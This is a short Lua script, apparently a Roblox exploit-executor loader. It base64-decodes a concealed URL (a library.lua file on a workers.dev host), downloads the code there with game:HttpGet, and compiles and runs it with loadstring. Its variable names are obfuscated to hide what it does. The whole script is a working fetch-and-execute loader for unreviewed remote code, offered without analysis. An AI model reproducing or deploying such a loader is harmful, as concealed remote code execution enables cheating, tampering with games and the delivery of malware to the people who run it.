print("BRNL » Loader started.")

local I0lO1I, lO1Il0I = pcall(function()
    local Il1lI0O = game:GetService("EncodingService")
    local lO0Il1l = "aHR0cHM6Ly9icm5sLWNkbi53YWZmbHljYXR0LndvcmtlcnMuZGV2L2xpYnJhcnkubHVh"

    local O1l0IlI = buffer.tostring(
        Il1lI0O:Base64Decode(buffer.fromstring(lO0Il1l))
    )

    print("BRNL » Downloading library.")

    local l1IlO0I = game:HttpGet(O1l0IlI)

    assert(type(l1IlO0I) == "string" and #l1IlO0I > 0, "Invalid or empty response.")

    print("BRNL » Download completed.")
    print("BRNL » Compiling library.")

    local OlI0l1I, lIl0O1I = loadstring(l1IlO0I)

    assert(type(OlI0l1I) == "function", tostring(lIl0O1I))

    print("BRNL » Executing library.")

    return OlI0l1I()
end)

if not I0lO1I then
    warn("BRNL » Loader failed: " .. tostring(lO1Il0I))
else
    print("BRNL » Execution completed.")
    return lO1Il0I
end
